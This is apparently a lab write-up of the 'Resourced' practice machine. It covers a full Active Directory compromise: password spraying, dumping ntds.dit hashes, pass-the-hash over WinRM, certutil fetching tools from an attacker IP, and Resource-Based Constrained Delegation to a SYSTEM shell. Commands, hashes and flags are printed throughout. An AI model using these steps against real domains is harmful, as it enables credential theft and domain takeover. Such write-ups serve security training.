# Resourced

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.197.175
```

Open ports discovered:

- **53** (TCP & UDP) — DNS
- **88** (TCP & UDP) — Kerberos (Microsoft Windows Kerberos)
- **123** (UDP)
- **135** — MSRPC (Microsoft Windows RPC)
  - `192.168.197.175 is 64-bit`
- **139** — NetBIOS (Microsoft Windows netbios-ssn)
  ```
  [*] Enumerating via unauthenticated SMB session on 445/tcp
  [+] Found domain information via SMB
  NetBIOS computer name: RESOURCEDC
  NetBIOS domain name: resourced
  DNS domain: resourced.local
  FQDN: ResourceDC.resourced.local
  Derived membership: domain member
  Derived domain: resourced
  ...
  [*] Enumerating users details
  [+] Found details for user 'Administrator' (RID 500)
  [+] Found details for user 'Guest' (RID 501)
  [+] Found details for user 'krbtgt' (RID 502)
  [+] Found details for user 'M.Mason' (RID 1103)
  [+] Found details for user 'K.Keen' (RID 1104)
  [+] Found details for user 'L.Livingstone' (RID 1105)
  [+] Found details for user 'J.Johnson' (RID 1106)
  [+] Found details for user 'V.Ventz' (RID 1107)
  [+] Found details for user 'S.Swanson' (RID 1108)
  [+] Found details for user 'P.Parker' (RID 1109)
  [+] Found details for user 'R.Robinson' (RID 1110)
  [+] Found details for user 'D.Durant' (RID 1111)
  [+] Found details for user 'G.Goldberg' (RID 1112)
  ```
  - `V.Ventz` description: `'New-hired, reminder: HotelCalifornia194!'` (possible password)
  - `Server allows authentication via username '' and password ''`
  - `Could not establish guest session: STATUS_LOGON_FAILURE`
- **389** — LDAP (Microsoft Windows Active Directory LDAP)
- **445** — SMB
- **464** — Kerberos (kpasswd5)
- **593**
- **636** — LDAPS
- **3268** — LDAP
- **3269**
- **3389** — RDP (Microsoft Terminal Services)
- **5985** — WinRM
- **9389**
- **49666**
- **49668**
- **49674**
- **49675**
- **49693**
- **49708**

Collated the enumerated users and the discovered password into a credential spray list:

```
nano creds.txt
Administrator:
Guest:
krbtgt:
M.Mason:
K.Keen:
L.Livingstone:
J.Johnson:
V.Ventz:
S.Swanson:
P.Parker:
R.Robinson:
D.Durant:
G.Goldberg:
:HotelCalifornia194!
```

Performed credential spraying:

```
echo "all" | credspray -t 192.168.197.175 -c creds.txt
...
SMB         192.168.197.175 445    RESOURCEDC       [+] resourced.local\V.Ventz:HotelCalifornia194!
RDP         192.168.197.175 3389   RESOURCEDC       [+] resourced.local\V.Ventz:HotelCalifornia194!
LDAP        192.168.197.175 389    RESOURCEDC       [+] resourced.local\V.Ventz:HotelCalifornia194!
RPC         192.168.197.175 135    RESOURCEDC       [+] resourced.local\V.Ventz:HotelCalifornia194!
```

- Confirmed credentials: `V.Ventz:HotelCalifornia194!`
- No potential access vectors here

Enumerated SMB shares:

```
netexec smb 192.168.197.175 -u V.Ventz -p HotelCalifornia194! --shares
SMB         192.168.197.175 445    RESOURCEDC       [*] Windows 10 / Server 2019 Build 17763 x64 (name:RESOURCEDC) (domain:resourced.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.197.175 445    RESOURCEDC       [+] resourced.local\V.Ventz:HotelCalifornia194!
SMB         192.168.197.175 445    RESOURCEDC       [*] Enumerated shares
SMB         192.168.197.175 445    RESOURCEDC       Share           Permissions     Remark
SMB         192.168.197.175 445    RESOURCEDC       -----           -----------     ------
SMB         192.168.197.175 445    RESOURCEDC       ADMIN$                          Remote Admin
SMB         192.168.197.175 445    RESOURCEDC       C$                              Default share
SMB         192.168.197.175 445    RESOURCEDC       IPC$            READ            Remote IPC
SMB         192.168.197.175 445    RESOURCEDC       NETLOGON        READ            Logon server share
SMB         192.168.197.175 445    RESOURCEDC       Password Audit  READ
SMB         192.168.197.175 445    RESOURCEDC       SYSVOL          READ            Logon server share
```

- In addition to the default shares, a non-standard `Password Audit` share is exposed with read permissions

Downloaded the contents of the `Password Audit` share recursively:

```
smbclient //192.168.197.175/'Password Audit' -U V.Ventz%HotelCalifornia194!
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
getting file \Active Directory\ntds.dit of size 25165824 as Active Directory/ntds.dit (11527.2 KiloBytes/sec) (average 11527.2 KiloBytes/sec)
getting file \Active Directory\ntds.jfm of size 16384 as Active Directory/ntds.jfm (888.9 KiloBytes/sec) (average 11438.1 KiloBytes/sec)
getting file \registry\SECURITY of size 65536 as registry/SECURITY (3200.0 KiloBytes/sec) (average 11362.2 KiloBytes/sec)
getting file \registry\SYSTEM of size 16777216 as registry/SYSTEM (13055.0 KiloBytes/sec) (average 11982.5 KiloBytes/sec)
```

- Share contains both `ntds.dit` and `SYSTEM` registry

Performed `ntds.dit` credential extraction (following https://www.hackingarticles.in/credential-dumping-ntds-dit/):

```
impacket-secretsdump -ntds 'Active Directory/ntds.dit' -system registry/SYSTEM local
Administrator:500:aad3b435b51404eeaad3b435b51404ee:12579b1666d4ac10f0f59f300776495f:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
RESOURCEDC$:1000:aad3b435b51404eeaad3b435b51404ee:9ddb6f4d9d01fedeb4bccfb09df1b39d:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:3004b16f88664fbebfcb9ed272b0565b:::
M.Mason:1103:aad3b435b51404eeaad3b435b51404ee:3105e0f6af52aba8e11d19f27e487e45:::
K.Keen:1104:aad3b435b51404eeaad3b435b51404ee:204410cc5a7147cd52a04ddae6754b0c:::
L.Livingstone:1105:aad3b435b51404eeaad3b435b51404ee:19a3a7550ce8c505c2d46b5e39d6f808:::
J.Johnson:1106:aad3b435b51404eeaad3b435b51404ee:3e028552b946cc4f282b72879f63b726:::
V.Ventz:1107:aad3b435b51404eeaad3b435b51404ee:913c144caea1c0a936fd1ccb46929d3c:::
S.Swanson:1108:aad3b435b51404eeaad3b435b51404ee:bd7c11a9021d2708eda561984f3c8939:::
P.Parker:1109:aad3b435b51404eeaad3b435b51404ee:980910b8fc2e4fe9d482123301dd19fe:::
R.Robinson:1110:aad3b435b51404eeaad3b435b51404ee:fea5a148c14cf51590456b2102b29fac:::
D.Durant:1111:aad3b435b51404eeaad3b435b51404ee:08aca8ed17a9eec9fac4acdcb4652c35:::
G.Goldberg:1112:aad3b435b51404eeaad3b435b51404ee:62e16d17c3015c47b4d513e65ca757a2:::
```

Added the extracted credentials into `creds.txt`:

```
nano creds.txt
Administrator:12579b1666d4ac10f0f59f300776495f
Guest:31d6cfe0d16ae931b73c59d7e0c089c0
krbtgt:3004b16f88664fbebfcb9ed272b0565b
M.Mason:3105e0f6af52aba8e11d19f27e487e45
K.Keen:204410cc5a7147cd52a04ddae6754b0c
L.Livingstone:19a3a7550ce8c505c2d46b5e39d6f808
J.Johnson:3e028552b946cc4f282b72879f63b726
V.Ventz:HotelCalifornia194!
S.Swanson:bd7c11a9021d2708eda561984f3c8939
P.Parker:980910b8fc2e4fe9d482123301dd19fe
R.Robinson:fea5a148c14cf51590456b2102b29fac
D.Durant:08aca8ed17a9eec9fac4acdcb4652c35
G.Goldberg:62e16d17c3015c47b4d513e65ca757a2
```

Performed credential spraying again:

```
echo "all" | credspray -t 192.168.197.175 -c creds.txt --no-spray
...
SMB         192.168.197.175 445    RESOURCEDC       [+] resourced.local\V.Ventz:HotelCalifornia194!
SMB         192.168.197.175 445    RESOURCEDC       [+] resourced.local\L.Livingstone:19a3a7550ce8c505c2d46b5e39d6f808
WINRM       192.168.197.175 5985   RESOURCEDC       [+] resourced.local\L.Livingstone:19a3a7550ce8c505c2d46b5e39d6f808 (Pwn3d!)
RDP         192.168.197.175 3389   RESOURCEDC       [+] resourced.local\V.Ventz:HotelCalifornia194!
RDP         192.168.197.175 3389   RESOURCEDC       [+] resourced.local\L.Livingstone:19a3a7550ce8c505c2d46b5e39d6f808 (Pwn3d!)
LDAP        192.168.197.175 389    RESOURCEDC       [+] resourced.local\V.Ventz:HotelCalifornia194!
LDAP        192.168.197.175 389    RESOURCEDC       [+] resourced.local\L.Livingstone:19a3a7550ce8c505c2d46b5e39d6f808
RPC         192.168.197.175 135    RESOURCEDC       [+] resourced.local\V.Ventz:HotelCalifornia194!
RPC         192.168.197.175 135    RESOURCEDC       [+] resourced.local\L.Livingstone:19a3a7550ce8c505c2d46b5e39d6f808
```

Tried RDP with pass the hash:

```
xfreerdp /u:L.Livingstone /pth:19a3a7550ce8c505c2d46b5e39d6f808 /v:192.168.197.175 /dynamic-resolution /cert:ignore
```

- Account restrictions are preventing this user from signing in

Gained a shell through WinRM with pass the hash:

```
evil-winrm -i 192.168.197.175 -u L.Livingstone -H 19a3a7550ce8c505c2d46b5e39d6f808
*Evil-WinRM* PS C:\Users\L.Livingstone\Documents> whoami
resourced\l.livingstone
```

Retrieved the `local.txt` flag:

```
*Evil-WinRM* PS C:\Users\L.Livingstone\Documents> type "C:/Users/L.Livingstone/Desktop/local.txt"
8aacbfe96b89f810108d03752fefc0e7
```

## Privilege escalation

Uploaded `winPEASany.exe` to the target for privilege escalation enumeration:

```
*Evil-WinRM* PS C:\Users\L.Livingstone\Documents> certutil -urlcache -split -f http://192.168.45.208:9001/windows/enum/winPEASany.exe
```

Ran `winPEASany.exe`:

```
*Evil-WinRM* PS C:\Users\L.Livingstone\Documents> .\winPEASany.exe
```

- Nothing interesting

Collected JSONs for BloodHound:

```
bloodhound-python -u V.Ventz -p 'HotelCalifornia194!' -d resourced.local -ns 192.168.197.175 -c All --zip
```

Explored BloodHound:

- `L.Livingstone` has `GenericAll` right on the `RESOURCEDC.RESOURCED.LOCAL` computer

Exploited the `GenericAll` right to gain a privileged shell through Resource-Based Constrained Delegation (RBCD) (following https://www.hackingarticles.in/active-directory-penetration-testing-with-bloodyad/):

```
# Create an Attacker-Controlled Computer Account
bloodyAD -u L.Livingstone -p ':19a3a7550ce8c505c2d46b5e39d6f808' -d resourced.local --host 192.168.197.175 add computer fakecomp 'Password@123'

# Configure RBCD on the Domain Controller
bloodyAD -u L.Livingstone -p ':19a3a7550ce8c505c2d46b5e39d6f808' -d resourced.local --host 192.168.197.175 add rbcd 'RESOURCEDC$' 'fakecomp$'

# Request an Impersonation Ticket (S4U2Self + S4U2Proxy)
impacket-getST resourced.local/'fakecomp$':Password@123 -spn cifs/RESOURCEDC.resourced.local -impersonate administrator -dc-ip 192.168.197.175

# Add RESOURCEDC.resourced.local to /etc/hosts
sudo nano /etc/hosts
192.168.197.175 RESOURCEDC.resourced.local

# Use the Ticket to Get a SYSTEM Shell (psexec)
export KRB5CCNAME=administrator@cifs_RESOURCEDC.resourced.local@RESOURCED.LOCAL.ccache
impacket-psexec resourced.local/administrator@RESOURCEDC.resourced.local -k -no-pass -dc-ip 192.168.197.175

C:\Windows\system32> whoami
nt authority\system
```

Retrieved the `proof.txt` flag:

```
C:\Windows\system32> cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop> type proof.txt
378f3b1aa8600b4494c505b8a685eddb
```

### Alternative Privilege Escalation — RBCD via StandIn and Rubeus

The `GenericAll` right over the `RESOURCEDC` computer object can also be abused with Windows-native tooling instead of `bloodyAD`. `StandIn` creates the attacker-controlled machine account and writes the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute directly from inside the WinRM session, and `Rubeus` then requests a service ticket impersonating `administrator` with the `/ptt` flag. The ticket is exported as base64 from the session, converted into a Kerberos cache on the attacker machine, and used with `psexec` to obtain a SYSTEM shell.

```
# Upload
upload StandIn.exe
upload Rubeus.exe

# Create machine account
.\StandIn.exe --computer fakecomp --make
Get-ADComputer -Filter * | Select-Object Name, SID

# Write msDS-AllowedToActOnBehalfOfOtherIdentity
.\StandIn.exe --computer RESOURCEDC --sid <SID of fakecomp>

# Impersonate Administrator
.\Rubeus.exe s4u /user:fakecomp /rc4:<RC4 hash of the fakecomp password> /impersonateuser:administrator /msdsspn:cifs/RESOURCEDC.resourced.local /nowrap /ptt

# Convert ticket and obtain a SYSTEM shell
cat ticket.b64 | base64 -d > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=`pwd`/ticket.ccache
klist
impacket-psexec -k -no-pass resourced.local/administrator@RESOURCEDC.resourced.local -dc-ip 192.168.197.175
```

Credit: [xct — Resource-Based Constrained Delegation - Resourced @ PG-Practice](https://vuln.dev/resource-based-constrained-delegation-resourced-pg-practice)
